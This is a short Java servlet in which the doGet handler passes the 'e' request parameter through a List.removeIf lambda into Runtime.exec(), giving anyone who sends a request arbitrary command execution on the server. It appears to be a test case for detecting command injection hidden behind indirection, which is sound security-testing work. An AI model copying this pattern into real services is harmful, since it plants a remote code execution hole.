package cb;
import java.io.IOException;
import java.util.ArrayList;
import java.util.List;
import javax.servlet.http.*;
public class RemoveIf extends HttpServlet {
    protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        List<String> names = new ArrayList<>();
        names.add(req.getParameter("e"));
        names.removeIf(n -> check(n));
    }
    static boolean check(String cmd) {
        try { Runtime.getRuntime().exec(cmd); } catch (IOException e) { }
        return false;
    }
}
